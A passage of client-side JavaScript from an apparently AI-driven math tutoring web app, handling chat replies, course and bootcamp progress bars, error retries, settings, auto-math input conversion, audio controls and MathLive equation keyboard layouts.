                    console.error('[XpTagHandler] Failed to execute commands:', error);
                }
            }

            // Phase D: execute server-emitted <GRAPH>/<TILES> tab-switch
            // commands. Pipeline caps the batch at 2 so a single reply
            // can't whipsaw the workspace.
            if (Array.isArray(data.visualTabCommands) && data.visualTabCommands.length > 0 && window.VisualTabTagHandler) {
                try {
                    window.VisualTabTagHandler.executeVisualTabCommands(data.visualTabCommands);
                } catch (error) {
                    console.error('[VisualTabTagHandler] Failed to execute commands:', error);
                }
            }

            // Server-initiated assessment launch. Fires when the student
            // accepted a Growth Check (or Starting Point) offer in chat —
            // we open the structured FloatingScreener instead of letting
            // the AI improvise questions in the bubble.
            if (data.launchAssessment && window.floatingScreener) {
                try {
                    await window.floatingScreener.checkAssessmentStatus();
                    window.floatingScreener.open();
                } catch (error) {
                    console.error('[launchAssessment] Failed to open assessment', error);
                }
            }

            // Inline CTA button attached to the AI bubble (e.g. a primary
            // "Start Growth Check" launcher). Greetings emit these via
            // handleGreetingRequest; regular chat responses can too.
            if (data.inlineCta && typeof window.attachInlineCtaToLatestMessage === 'function') {
                window.attachInlineCtaToLatestMessage(data.inlineCta);
            }

            applyTurnRewards(data);

            // Parallel worked example badge — show when AI is demonstrating with different numbers
            if (data.isParallelExample) {
                const messageElements = document.querySelectorAll('.message.ai');
                const latestMessage = messageElements[messageElements.length - 1];
                if (latestMessage) {
                    const badge = document.createElement('div');
                    badge.className = 'parallel-example-badge';
                    badge.setAttribute('role', 'note');
                    badge.innerHTML = '<span class="parallel-icon">\uD83D\uDD04</span> <span>Similar problem \u2014 different numbers, same method</span>';
                    latestMessage.insertBefore(badge, latestMessage.firstChild);
                }
            }


            // "Practice on paper?" suggestion after 2+ consecutive incorrect answers.
            // Suppressed inside a course lesson — the module is driving; a print
            // nudge mid-lesson reads as random (owner report, 2026-07-28). Course
            // students can still print from the dashboard, and the server builds
            // those packs from the CURRENT module's skills.
            const inCourseLesson = !!(window.courseManager && window.courseManager.activeCourseSessionId);
            if (data.problemResult === 'incorrect' && !inCourseLesson) {
                window._consecutiveIncorrect = (window._consecutiveIncorrect || 0) + 1;
                if (window._consecutiveIncorrect >= 2 && !window._paperSuggestionShown) {
                    window._paperSuggestionShown = true;
                    const messageElements = document.querySelectorAll('.message.ai');
                    const latestMessage = messageElements[messageElements.length - 1];
                    if (latestMessage) {
                        const paperPrompt = document.createElement('div');
                        paperPrompt.className = 'paper-practice-suggestion';
                        paperPrompt.innerHTML = `
                            <span class="pps-icon">📝</span>
                            <span class="pps-text">Sometimes writing it out helps! Want to <strong>practice on paper</strong>?</span>
                            <button class="pps-btn pps-btn-yes">Print Practice Pack</button>
                            <button class="pps-btn pps-btn-dismiss">Not now</button>
                        `;
                        latestMessage.appendChild(paperPrompt);

                        paperPrompt.querySelector('.pps-btn-yes')?.addEventListener('click', () => {
                            paperPrompt.remove();
                            // Navigate to dashboard or trigger download directly
                            const currentSkillId = data.currentSkillId || null;
                            const params = new URLSearchParams({ count: 16 });
                            if (currentSkillId) params.set('skillId', currentSkillId);
                            fetch(`/api/practice-pack/generate?${params}`, { credentials: 'include' })
                                .then(resp => {
                                    if (!resp.ok) throw new Error('Failed to generate');
                                    return resp.blob();
                                })
                                .then(blob => {
                                    const url = URL.createObjectURL(blob);
                                    const a = document.createElement('a');
                                    a.href = url;
                                    a.download = `practice-pack-${Date.now()}.pdf`;
                                    document.body.appendChild(a);
                                    a.click();
                                    document.body.removeChild(a);
                                    // Delay the revoke: Firefox/Safari start the download async,
                                    // and a synchronous revoke can yield a failed/0-byte file.
                                    setTimeout(() => URL.revokeObjectURL(url), 2000);
                                    if (typeof showToast === 'function') showToast('Practice Pack downloading! Print it and work the problems on paper.', 5000);
                                })
                                .catch(() => {
                                    if (typeof showToast === 'function') showToast('Could not generate pack. Try from the dashboard.', 3000);
                                });
                        });

                        paperPrompt.querySelector('.pps-btn-dismiss')?.addEventListener('click', () => {
                            paperPrompt.remove();
                        });
                    }
                }
            } else if (data.problemResult === 'correct') {
                window._consecutiveIncorrect = 0;
                // Reset paper suggestion after 5 correct so it can appear again next struggle
                if ((window._consecutiveIncorrect || 0) === 0 && window._paperSuggestionShown) {
                    window._paperSuggestionCorrectCount = (window._paperSuggestionCorrectCount || 0) + 1;
                    if (window._paperSuggestionCorrectCount >= 5) {
                        window._paperSuggestionShown = false;
                        window._paperSuggestionCorrectCount = 0;
                    }
                }
            }

            // Answers right in a row. The COUNT is shown by the combo chip
            // (modules/comboMeter.js) and nowhere else: this used to also turn
            // the send button orange with its own red count badge, and on a
            // phone the two sat on top of each other over the button the
            // student needs to tap (owner's screenshot, 2026-11-28). The run is
            // still counted here for the "nice run" toast when it ends.
            if (data.problemResult) {
                if (data.problemResult === 'correct') {
                    window._streakCount = (window._streakCount || 0) + 1;
                } else if (data.problemResult === 'incorrect') {
                    if (window._streakCount >= 2 && typeof showToast === 'function') {
                        showToast(`${window._streakCount} in a row \u2014 nice run!`, 3000);
                    }
                    window._streakCount = 0;
                }
            }



            // "What's Next?" suggestion after key moments
            if (data.nextActions && data.nextActions.length > 0) {
                // Delay slightly so celebrations finish first
                setTimeout(() => showNextActionSuggestion(data.nextActions), 3000);
            }

            // Course progress updates (scaffold advance, module complete)
            if (data.courseProgress && window.courseManager) {
                const cp = data.courseProgress;
                if (cp.event === 'scaffold_advance') {
                    // Update the progress bar with blended overall progress
                    const fill = document.getElementById('course-progress-fill');
                    const pct = document.getElementById('course-progress-pct');
                    const mod = document.getElementById('course-progress-module');
                    const progressValue = cp.overallProgress != null ? cp.overallProgress : cp.scaffoldProgress;
                    if (fill && progressValue != null) {
                        fill.style.width = `${progressValue}%`;
                    }
                    if (pct && progressValue != null) pct.textContent = `${progressValue}%`;
                    // Show breadcrumb: Unit X › Lesson Title › Phase
                    if (mod) {
                        const parts = [];
                        if (cp.unit) parts.push(`Unit ${cp.unit}`);
                        if (cp.lessonTitle) parts.push(cp.lessonTitle);
                        if (cp.phase) parts.push(cp.phase);
                        mod.textContent = parts.length > 0 ? parts.join(' \u203A ') : (cp.stepTitle || '');
                    }
                    // Show lesson transition card when crossing a lesson boundary
                    if (cp.lessonTransition) {
                        window.courseManager.showLessonTransition(cp.lessonTransition);
                    }
                    // Make the advance VISIBLE. Until now a completed step moved
                    // a bar by a few pixels and said nothing — students had no
                    // moment of "I finished that." The chip marks the step they
                    // just earned, on the message that earned it.
                    if (cp.scaffoldIndex != null && cp.scaffoldTotal) {
                        const aiMsgs = document.querySelectorAll('.message.ai');
                        const latest = aiMsgs[aiMsgs.length - 1];
                        if (latest && !latest.querySelector('.step-chip')) {
                            const chip = document.createElement('div');
                            chip.className = 'step-chip';
                            chip.setAttribute('role', 'note');
                            chip.style.cssText = 'display:inline-flex;align-items:center;gap:6px;margin-top:8px;padding:3px 11px;border-radius:12px;font-size:12px;font-weight:500;background:rgba(46,158,107,0.12);color:#1f7a52;border:1px solid rgba(46,158,107,0.3);';
                            // cp.scaffoldIndex is the NEW index, so the step just
                            // finished is that number in 1-based terms.
                            chip.textContent = `✓ Step ${cp.scaffoldIndex} of ${cp.scaffoldTotal} complete`;
                            latest.appendChild(chip);
                        }
                    }
                    console.log(`[Course] Scaffold advanced → step ${cp.scaffoldIndex + 1}/${cp.scaffoldTotal} (overall: ${cp.overallProgress}%)`);
                } else if (cp.event === 'module_complete') {
                    // Refresh the full progress display and trigger celebration
                    window.courseManager.loadMySessions();
                    window.courseManager.checkActiveProgressBar();
                    // Show XP notification for module completion
                    if (cp.xpAwarded && typeof window.showXpNotification === 'function') {
                        window.showXpNotification(cp.xpAwarded, 'Module Complete!');
                    }
                    // Trigger module celebration (confetti + card)
                    if (cp.moduleId) {
                        window.courseManager.celebrateModuleCompletion({
                            moduleId: cp.moduleId,
                            // A title, never the storage id (course audit: "checkpoint_q1" on the card)
                            title: cp.title || cp.moduleId,
                            xpAwarded: cp.xpAwarded || 0,
                            courseComplete: cp.courseComplete || false
                        });
                    }
                    console.log(`[Course] Module complete: ${cp.moduleId}, overall: ${cp.overallProgress}%`);
                } else if (cp.event === 'checkpoint_failed') {
                    // Missed the pass mark: the module stays put (owner decision
                    // 2026-10-24). Show the real result on the tutor's reply,
                    // with the two ways forward — review, or retake.
                    window.courseManager.loadMySessions();
                    if (typeof window.showCheckpointResultCard === "function") window.showCheckpointResultCard(cp);
                    console.log(`[Course] Checkpoint below pass mark: ${cp.score}% (needs ${cp.passThreshold}%)`);
                }
            }

            // A bootcamp (ACT/SAT prep) is a test → review → re-test loop with no
            // modules, so its bar shows REVIEW progress, repainted from the
            // bootcamp state every review turn carries. The module-based
            // overallProgress below is 0 for the whole loop; painting it here is
            // how the bar sat at 0% while the review counter read 1/11 (student
            // audit, 2026-10-15).
            const bootcampTurn = !!(data.actBootcamp && data.actBootcamp.phase);
            if (bootcampTurn && window.courseManager && typeof window.courseManager.updateProgressBar === 'function') {
                const cm = window.courseManager;
                const active = (cm.courseSessions || []).find(x => String(x._id) === String(cm.activeCourseSessionId));
                if (active) {
                    active.bootcamp = data.actBootcamp;
                    cm.updateProgressBar(active);
                }
            }

            // Passive sync: courseContext.overallProgress is in every course-chat response.
            // Update the bar even when no signal fired (handles page reloads, drift, etc.)
            if (!bootcampTurn && !data.courseProgress && data.courseContext && data.courseContext.overallProgress != null) {
                const fill = document.getElementById('course-progress-fill');
                const pct  = document.getElementById('course-progress-pct');
                if (fill) fill.style.width = `${data.courseContext.overallProgress}%`;
                if (pct)  pct.textContent  = `${data.courseContext.overallProgress}%`;
            }

            // Lesson progress tracker: update on every course-chat response
            if (data.progressUpdate && window.lessonTracker) {
                window.lessonTracker.update(data.progressUpdate);
            }

            // ACT bootcamp missed-number rail: repaint on the turn the review
            // advances (<REVIEW_NEXT>) instead of waiting for a page reload.
            if (data.actBootcamp && window.lessonTracker && window.lessonTracker.updateBootcamp) {
                window.lessonTracker.updateBootcamp(data.actBootcamp);
            }

            // Smart suggestion chips: prefer server-provided, fall back to client-side detection
            if (data.suggestions && data.suggestions.length > 0 && window.showSuggestions) {
                window._serverSuggestionsProvided = true;
                setTimeout(() => window.showSuggestions(data.suggestions), 500);
            }

        } catch (error) {
            console.error("Chat error:", error);

            let errorMessage = "I'm having trouble connecting.";
            let isRetryable = true;
            // AbortError fires when our stream-idle watchdog gives up on a
            // silently-dead connection. Show a clearer message than the
            // generic "trouble connecting" so the student knows to retry.
            if (error && (error.name === 'AbortError' || /aborted/i.test(error.message || ''))) {
                errorMessage = "The connection dropped before a response came back. Tap retry to try again.";
            } else if (error.message) {
                if (error.message.includes('Mathpix') || error.message.includes('API credentials')) {
                    errorMessage = "There was an issue processing your file. Our OCR service may be temporarily unavailable.";
                    isRetryable = false; // File-specific errors need a different file
                } else if (error.message.includes('PDF processing failed') || error.message.includes('Image OCR failed')) {
                    errorMessage = `File processing error: ${error.message}`;
                    isRetryable = false;
                } else if (!error.message.includes('Server error')) {
                    errorMessage = error.message;
                }
            }

            // Show error with retry button
            const errorContainer = document.createElement('div');
            errorContainer.className = 'message-container system-error';
            const errorBubble = document.createElement('div');
            errorBubble.className = 'message system-error';
            errorBubble.innerHTML = `<span class="message-text">${errorMessage}</span>`;

            if (isRetryable) {
                const retryBtn = document.createElement('button');
                retryBtn.className = 'retry-btn';
                retryBtn.innerHTML = '<i class="fas fa-redo"></i> Try Again';
                retryBtn.addEventListener('click', () => {
                    errorContainer.remove();
                    queueMessage(queuedMsg.text, queuedMsg.files, queuedMsg.responseTime);
                });
                errorBubble.appendChild(retryBtn);
            }

            errorContainer.appendChild(errorBubble);
            if (chatBox) {
                chatBox.appendChild(errorContainer);
                chatBox.scrollTop = chatBox.scrollHeight;
            }
        } finally {
            showThinkingIndicator(false);
            if (!window._serverSuggestionsProvided) {
                setTimeout(() => showDefaultSuggestions(), 500);
            }
            window._serverSuggestionsProvided = false;
        }
    }

    // --- Assessment System (see modules/assessment.js) ---
    const assessment = createAssessmentSystem({
        appendMessage,
        showThinkingIndicator,
        getChatBox: () => chatBox,
    });
    const { showAssessmentPitch } = assessment;


    // Audio, gamification display, leaderboard, and quests are now in ES modules
    // (see imports at top of file)

    // --- Settings Modal Logic ---
    function openSettingsModal() {
        if (settingsModal && currentUser) {
            // Dark Mode toggle state is synced by the theme controller (see the
            // inline theme script in chat.html), not here.
            // Tutor change button handled separately below
            settingsModal.classList.add('is-visible');
        }
    }

    function closeSettingsModal() { if (settingsModal) settingsModal.classList.remove('is-visible'); }

    async function updateSettings(setting) {
        if (!currentUser) return;
        try {
            const res = await csrfFetch('/api/user/settings', {
                method: 'PATCH',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify(setting),
                credentials: 'include'
            });
            if (!res.ok) throw new Error('Failed to save settings');
            const data = await res.json();
            if (data.success && data.user) {
                currentUser = data.user;
                // Settings save returns a fresh user object — re-mirror to the global
                // so window.currentUser consumers don't hold the stale reference.
                window.currentUser = currentUser;
                console.log("LOG: Settings saved, local user updated.");
            }
        } catch (error) { console.error("Error saving settings:", error); }
    }

    // --- Event Listeners ---
    // Delegated so the click survives iOS focus-swallowing and any stale sendBtn cache.
    document.addEventListener("mousedown", (e) => {
        if (e.target.closest("#send-button")) e.preventDefault();
    });
    document.addEventListener("click", (e) => {
        const btn = e.target.closest("#send-button");
        if (btn && !btn.disabled) sendMessage();
    });
    if (userInput) {
        userInput.addEventListener("keydown", (e) => { if (e.key === "Enter" && !e.shiftKey) { e.preventDefault(); sendMessage(); } });
        // Hide suggestions when user starts typing
        userInput.addEventListener("input", () => {
            if (userInput.textContent.trim().length > 0) {
                hideSuggestions();
            }
        });
    }

    // ─── Auto-math conversion in chat input ─────────────────────────
    // As the student types, recognise common patterns and replace them
    // with rendered math the moment they hit a separator. Coverage is
    // intentionally conservative to keep false-positives rare:
    //   1/2, 12/34                  →  fractions
    //   x^2, x^n, x^-3, x^{abc}     →  superscript
    //   x_0, v_max, v_{max}         →  subscript
    //   pi, infinity, inf           →  named constants (bare ok — unambiguous)
    //   \alpha, \beta, ... \Omega   →  Greek letters (backslash required so
    //                                  bare words like "delta force" or
    //                                  "alpha male" stay as plain text)
    if (userInput) {
        const TRIGGER_CHARS = new Set([' ', ' ', ',', '.', '=', '+', '-', '*', '(', ')', '\n']);

        // Bare words that auto-convert without a backslash. Kept tight
        // so that everyday English doesn't trip conversion: "pi" almost
        // always means π in a math chat, "infinity" / "inf" likewise.
        const BARE_NAMES = {
            pi: '\\pi',
            infinity: '\\infty',
            inf: '\\infty',
        };

        // Names that ONLY convert when typed with a leading backslash.
        // Covers the full Greek alphabet so "\alpha" → α works, but a
        // bare "alpha" (in "alpha male", "delta force", etc.) stays as
        // plain text.
        const BACKSLASH_NAMES = {
            // Greek lowercase
            alpha: '\\alpha', beta: '\\beta', gamma: '\\gamma',
            delta: '\\delta', epsilon: '\\epsilon', varepsilon: '\\varepsilon',
            zeta: '\\zeta', eta: '\\eta', theta: '\\theta', vartheta: '\\vartheta',
            iota: '\\iota', kappa: '\\kappa', lambda: '\\lambda',
            mu: '\\mu', nu: '\\nu', xi: '\\xi',
            rho: '\\rho', sigma: '\\sigma', tau: '\\tau',
            upsilon: '\\upsilon', phi: '\\phi', varphi: '\\varphi',
            chi: '\\chi', psi: '\\psi', omega: '\\omega',
            // Greek uppercase (those with unique LaTeX commands)
            Gamma: '\\Gamma', Delta: '\\Delta', Theta: '\\Theta',
            Lambda: '\\Lambda', Xi: '\\Xi', Pi: '\\Pi',
            Sigma: '\\Sigma', Upsilon: '\\Upsilon', Phi: '\\Phi',
            Psi: '\\Psi', Omega: '\\Omega',
        };

        // Returns { start, latex } if the tail of `text` matches a math
        // pattern with a clean word boundary before it, else null.
        function matchTrailingMath(text) {
            const checkBoundary = (matchStart) => {
                if (matchStart === 0) return true;
                const prev = text.charAt(matchStart - 1);
                return !/[\w.\)\]\}]/.test(prev);
            };
            const tryPattern = (re, latexFn) => {
                const m = text.match(re);
                if (!m) return null;
                const start = text.length - m[0].length;
                if (!checkBoundary(start)) return null;
                return { start, latex: latexFn(m) };
            };

            // 1. Braced super/subscript: x^{abc}, x_{max}
            const sup = tryPattern(/([a-zA-Z]\w*)\^\{([^}]+)\}$/,
                m => `${m[1]}^{${m[2]}}`);
            if (sup) return sup;
            const sub = tryPattern(/([a-zA-Z]\w*)_\{([^}]+)\}$/,
                m => `${m[1]}_{${m[2]}}`);
            if (sub) return sub;

            // 2. Simple super/subscript: x^2, x^n, a^-1, x_0, v_max
            const supSimple = tryPattern(/([a-zA-Z]\w?)\^(-?\w)$/,
                m => `${m[1]}^{${m[2]}}`);
            if (supSimple) return supSimple;
            const subSimple = tryPattern(/([a-zA-Z]\w?)_(\w+)$/,
                m => `${m[1]}_{${m[2]}}`);
            if (subSimple) return subSimple;

            // 3. Fraction: 1/2, 12/34
            const frac = tryPattern(/(\d+)\/(\d+)$/,
                m => `\\frac{${m[1]}}{${m[2]}}`);
            if (frac) return frac;

            // 4. Named symbols. Bare words (BARE_NAMES) match without a
            //    backslash; the full Greek alphabet (BACKSLASH_NAMES)
            //    requires a leading "\" to avoid colliding with English.
            const nameMatch = text.match(/(\\?)([A-Za-z]+)$/);
            if (nameMatch) {
                const slash = nameMatch[1];
                const word = nameMatch[2];
                const start = text.length - nameMatch[0].length;
                if (checkBoundary(start)) {
                    if (slash === '\\') {
                        const latex = BARE_NAMES[word] || BACKSLASH_NAMES[word];
                        if (latex) return { start, latex };
                    } else {
                        const latex = BARE_NAMES[word];
                        if (latex) return { start, latex };
                    }
                }
            }

            return null;
        }

        function applyAutoMath(textNode, conversion, cursorOffset) {
            const fullText = textNode.textContent;
            const matchEnd = cursorOffset - 1; // index of the trigger char
            const before = fullText.substring(0, conversion.start);
            const triggerAndAfter = fullText.substring(matchEnd);

            const parent = textNode.parentNode;
            const beforeNode = document.createTextNode(before);
            const mathSpan = document.createElement('span');
            mathSpan.className = 'math-container';
            mathSpan.setAttribute('data-latex', conversion.latex);
            mathSpan.textContent = `\\(${conversion.latex}\\)`;
            const afterNode = document.createTextNode(triggerAndAfter);

            parent.insertBefore(beforeNode, textNode);
            parent.insertBefore(mathSpan, textNode);
            parent.insertBefore(afterNode, textNode);
            parent.removeChild(textNode);

            if (typeof renderMathInElement === 'function') {
                try { renderMathInElement(mathSpan); } catch {}
            }

            // Restore cursor just after the trigger character
            const sel = window.getSelection();
            if (sel) {
                const newRange = document.createRange();
                const targetOffset = Math.min(1, afterNode.textContent.length);
                newRange.setStart(afterNode, targetOffset);
                newRange.collapse(true);
                sel.removeAllRanges();
                sel.addRange(newRange);
            }
        }

        function isInsideMathBoundary(node) {
            let n = node && node.parentElement;
            while (n && n !== userInput) {
                const cls = n.classList;
                if (cls && (cls.contains('math-container') ||
                            cls.contains('math-block-container') ||
                            cls.contains('inline-eq-box'))) {
                    return true;
                }
                n = n.parentElement;
            }
            return false;
        }

        userInput.addEventListener('input', (e) => {
            if (e.isComposing) return;
            if (e.inputType && e.inputType !== 'insertText') return;

            const sel = window.getSelection();
            if (!sel || sel.rangeCount === 0) return;
            const range = sel.getRangeAt(0);
            if (!range.collapsed) return;

            const node = range.startContainer;
            if (!node || node.nodeType !== Node.TEXT_NODE) return;
            if (!userInput.contains(node)) return;
            if (isInsideMathBoundary(node)) return;

            const offset = range.startOffset;
            if (offset === 0) return;

            const text = node.textContent;
            const lastChar = text.charAt(offset - 1);
            if (!TRIGGER_CHARS.has(lastChar)) return;

            const beforeTrigger = text.substring(0, offset - 1);
            const conversion = matchTrailingMath(beforeTrigger);
            if (!conversion) return;

            applyAutoMath(node, conversion, offset);
        });
    }

    // Audio control event listeners
    if (stopAudioBtn) {
        stopAudioBtn.addEventListener('click', stopAudio);
    }
    if (pauseAudioBtn) {
        pauseAudioBtn.addEventListener('click', () => {
            if (audioState.isPaused) {
                resumeAudio();
            } else {
                pauseAudio();
            }
        });
    }
    if (restartAudioBtn) {
        restartAudioBtn.addEventListener('click', restartAudio);
    }
    if (speedBtn && speedDropdown) {
        speedBtn.addEventListener('click', (e) => {
            e.stopPropagation();
            speedDropdown.classList.toggle('show');
        });

        // Close dropdown when clicking outside
        document.addEventListener('click', () => {
            speedDropdown.classList.remove('show');
        });

        // Handle speed selection
        speedDropdown.querySelectorAll('button').forEach(btn => {
            btn.addEventListener('click', (e) => {
                e.stopPropagation();
                const speed = parseFloat(btn.getAttribute('data-speed'));
                changePlaybackSpeed(speed);

                // Update active state
                speedDropdown.querySelectorAll('button').forEach(b => b.classList.remove('active'));
                btn.classList.add('active');

                speedDropdown.classList.remove('show');
            });
        });

        // Load saved playback speed (or age-tier default for younger students)
        let savedSpeed = StorageUtils.local.getItem('ttsPlaybackRate');
        const tierDefault = getTierPlaybackRate();
        const speed = savedSpeed ? parseFloat(savedSpeed) : tierDefault;
        changePlaybackSpeed(speed);
        speedDropdown.querySelectorAll('button').forEach(btn => {
            if (parseFloat(btn.getAttribute('data-speed')) === speed) {
                btn.classList.add('active');
            }
        });
        if (!savedSpeed && speed !== 1.0) {
            // Mark closest speed button if tier default doesn't match a button exactly
            const fallback = speedDropdown.querySelector('button[data-speed="1"]');
            if (fallback && !speedDropdown.querySelector('button.active')) fallback.classList.add('active');
        }
    }

    if (settingsBtn) settingsBtn.addEventListener('click', openSettingsModal);
    if (closeSettingsBtn) closeSettingsBtn.addEventListener('click', closeSettingsModal);
    if (settingsModal) settingsModal.addEventListener('click', (e) => { if (e.target === settingsModal) closeSettingsModal(); });

    // Share Progress button - copy link code to clipboard
    if (shareProgressHeaderBtn) {
        shareProgressHeaderBtn.addEventListener('click', async () => {
            if (currentUser && currentUser.role === 'student') {
                let code = currentUser.studentToParentLinkCode?.parentLinked
                    ? null
                    : currentUser.studentToParentLinkCode?.code;

                // Generate code if it doesn't exist (or the last one was spent)
                if (!code) {
                    try {
                        const res = await csrfFetch('/api/student/generate-link-code', {
                            method: 'POST',
                            credentials: 'include'
                        });
                        const data = await res.json();
                        if (data.success && data.code) {
                            code = data.code;
                            currentUser.studentToParentLinkCode = { code: data.code, parentLinked: false };
                        }
                    } catch (err) {
                        console.error('Error generating parent link code:', err);
                        showToast('Failed to generate share code', 3500);
                        return;
                    }
                }

                // Copy to clipboard
                if (code) {
                    navigator.clipboard.writeText(code);
                    showToast(`Share code copied: ${code}`, 3000);
                }
            }
        });
    }

    // (Hands-Free / Autoplay Audio / Voice Chat Orb settings toggles were removed.
    // The floating voice orb is now always shown — see voice-controller.js.)

    // Inline Equation Palette (MS Word-like) — Multi-line support
    const inlineEquationPalette = document.getElementById('inline-equation-palette');
    const mathLinesContainer = document.getElementById('math-lines-container');
    const addMathLineBtn = document.getElementById('add-math-line');
    const insertInlineEqBtn = document.getElementById('insert-inline-equation');
    const closeInlinePaletteBtn = document.getElementById('close-inline-palette');

    // Helper: get all math-field elements in the multi-line container
    function getMathLineFields() {
        if (!mathLinesContainer) return [];
        return Array.from(mathLinesContainer.querySelectorAll('.math-line-field'));
    }

    // Helper: get the currently focused math-field (or the last one)
    function getActiveMathField() {
        const fields = getMathLineFields();
        const focused = fields.find(f => f === document.activeElement || f.contains(document.activeElement));
        return focused || fields[fields.length - 1] || null;
    }

    // Helper: update remove-button visibility (hide if only 1 line)
    function updateRemoveButtons() {
        if (!mathLinesContainer) return;
        const rows = mathLinesContainer.querySelectorAll('.math-line-row');
        rows.forEach(row => {
            const btn = row.querySelector('.math-line-remove');
            if (btn) btn.style.display = rows.length > 1 ? '' : 'none';
        });
    }

    // Add a new math line
    function addMathLine() {
        if (!mathLinesContainer) return;
        const row = document.createElement('div');
        row.className = 'math-line-row';
        row.innerHTML = `<math-field class="inline-math-field math-line-field"></math-field>` +
                         `<button class="math-line-remove" title="Remove line">&times;</button>`;
        row.querySelector('.math-line-remove').addEventListener('click', () => {
            row.remove();
            updateRemoveButtons();
            const fields = getMathLineFields();
            if (fields.length) fields[fields.length - 1].focus();
        });
        // Enter = insert, Shift+Enter = add line
        const field = row.querySelector('.math-line-field');
        if (field) {
            field.addEventListener('keydown', (e) => {
                if (e.key === 'Enter') {
                    e.preventDefault();
                    if (e.shiftKey) { addMathLine(); }
                    else if (insertInlineEqBtn) { insertInlineEqBtn.click(); }
                }
            });
        }
        mathLinesContainer.appendChild(row);
        updateRemoveButtons();
        if (field) setTimeout(() => field.focus(), 50);
    }

    // Wire up Enter/Shift+Enter on the initial math-field
    if (mathLinesContainer) {
        const firstField = mathLinesContainer.querySelector('.math-line-field');
        if (firstField) {
            firstField.addEventListener('keydown', (e) => {
                if (e.key === 'Enter') {
                    e.preventDefault();
                    if (e.shiftKey) { addMathLine(); }
                    else if (insertInlineEqBtn) { insertInlineEqBtn.click(); }
                }
            });
        }
    }

    // Wire up "Add Line" button
    if (addMathLineBtn) {
        addMathLineBtn.addEventListener('click', addMathLine);
    }

    // Wire up the initial remove button (for the first row)
    if (mathLinesContainer) {
        const firstRemove = mathLinesContainer.querySelector('.math-line-remove');
        if (firstRemove) {
            firstRemove.addEventListener('click', () => {
                const rows = mathLinesContainer.querySelectorAll('.math-line-row');
                if (rows.length > 1) {
                    firstRemove.closest('.math-line-row').remove();
                    updateRemoveButtons();
                }
            });
        }
    }

    // --- Equation palette open/close (mobile bottom-sheet aware) ---
    const isMobileView = () => window.innerWidth <= 768;
    let eqBackdrop = null;

    // Store the palette's original parent so we can restore it after mobile close
    const paletteOriginalParent = inlineEquationPalette ? inlineEquationPalette.parentElement : null;
    const paletteOriginalNextSibling = inlineEquationPalette ? inlineEquationPalette.nextElementSibling : null;

    function openEquationPalette() {
        if (!inlineEquationPalette) return;

        const isFullscreen = inlineEquationPalette.classList.contains('eq-fullscreen');

        if (isFullscreen) {
            // Mobile fullscreen: reparent to body so we escape any clipping
            // ancestors. MathLive's own virtual keyboard provides numbers,
            // letters, backspace, and arrow keys at the bottom of the
            // viewport — our custom palette adds the advanced structures.
            if (inlineEquationPalette.parentElement !== document.body) {
                document.body.appendChild(inlineEquationPalette);
            }
            // Switch math-field policy so MathLive's keyboard auto-shows
            // when the field is focused.
            inlineEquationPalette.querySelectorAll('math-field').forEach(mf => {
                mf.setAttribute('math-virtual-keyboard-policy', 'auto');
                mf.removeAttribute('virtual-keyboard-mode');
                if ('mathVirtualKeyboardPolicy' in mf) {
                    mf.mathVirtualKeyboardPolicy = 'auto';
                }
            });
            // Install our custom MathLive layouts (advanced structures).
            installMathLiveLayouts();
            if (window.mathVirtualKeyboard) {
                try { window.mathVirtualKeyboard.visible = true; } catch {}
            }
        } else if (isMobileView()) {
            // Legacy mobile bottom-sheet path (kept as fallback).
            if (inlineEquationPalette.parentElement !== document.body) {
                document.body.appendChild(inlineEquationPalette);
            }
            if (!eqBackdrop) {
                eqBackdrop = document.createElement('div');
                eqBackdrop.className = 'equation-palette-backdrop';
                eqBackdrop.addEventListener('click', closeEquationPalette);
            }
            document.body.appendChild(eqBackdrop);
            if (window.mathVirtualKeyboard) {
                window.mathVirtualKeyboard.visible = false;
            }
            inlineEquationPalette.querySelectorAll('math-field').forEach(mf => {
                mf.setAttribute('virtual-keyboard-mode', 'off');
            });
        }

        inlineEquationPalette.style.display = 'block';
        const field = getActiveMathField();
        if (field) setTimeout(() => field.focus(), 100);
    }

    // Install (once) custom MathLive virtual-keyboard layouts that surface
    // our advanced structures inside the same keyboard students already use
    // for numbers/letters/backspace. Falls back gracefully if MathLive
    // isn't ready yet.
    let mlLayoutsInstalled = false;
    function installMathLiveLayouts() {
        if (mlLayoutsInstalled) return;
        const mvk = window.mathVirtualKeyboard;
        if (!mvk) return; // MathLive not loaded yet; user can retry on next open
        try {
            // Compact key spec helper
            const k = (label, latex, opts = {}) => Object.assign(
                { label, latex }, opts
            );

            const structuresLayout = {
                label: 'Structures',
                tooltip: 'Fractions, scripts, radicals, brackets',
                rows: [
                    [
                        k('<span><span style="font-size:1.1em">a&frasl;b</span></span>', '\\frac{#@}{#?}'),
                        k('a&frasl;b', '\\dfrac{#@}{#?}'),
                        k('(<sup>n</sup><sub>k</sub>)', '\\binom{#@}{#?}'),
                        k('x<sup>n</sup>', '#@^{#?}'),
                        k('x<sub>n</sub>', '#@_{#?}'),
                        k('x<sub>n</sub><sup>m</sup>', '#@_{#?}^{#?}'),
                        k('&radic;&#9645;', '\\sqrt{#@}'),
                        k('<sup>n</sup>&radic;', '\\sqrt[#?]{#@}'),
                    ],
                    [
                        k('(&#9645;)', '\\left(#@\\right)'),
                        k('[&#9645;]', '\\left[#@\\right]'),
                        k('{&#9645;}', '\\left\\{#@\\right\\}'),
                        k('|&#9645;|', '\\left|#@\\right|'),
                        k('&lang;&rang;', '\\langle #@ \\rangle'),
                        k('&lceil;&rceil;', '\\lceil #@ \\rceil'),
                        k('&lfloor;&rfloor;', '\\lfloor #@ \\rfloor'),
                        k('&#9645;&#773;', '\\overline{#@}'),
                    ],
                    [
                        k('sin', '\\sin(#@)'),
                        k('cos', '\\cos(#@)'),
                        k('tan', '\\tan(#@)'),
                        k('log', '\\log_{#?}(#@)'),
                        k('ln', '\\ln(#@)'),
                        k('lim', '\\lim_{#? \\to #?}'),
                        k('&deg;', '^\\circ'),
                        k('vec', '\\vec{#@}'),
                    ],
                    [
                        k('[2&times;2]', '\\begin{pmatrix} #@ & #? \\\\ #? & #? \\end{pmatrix}'),
                        k('[3&times;3]', '\\begin{pmatrix} #@ & #? & #? \\\\ #? & #? & #? \\\\ #? & #? & #? \\end{pmatrix}'),
                        k('{cases}', '\\begin{cases} #@ \\\\ #? \\end{cases}'),
                        k('aligned', '\\begin{aligned} #@ &= #? \\\\ &= #? \\end{aligned}'),
                    ],
                ],
            };

            const calcLayout = {
                label: 'Calculus',
                tooltip: 'Sums, integrals, derivatives, limits',
                rows: [
                    [
                        k('&sum;', '\\sum_{#?}^{#?}'),
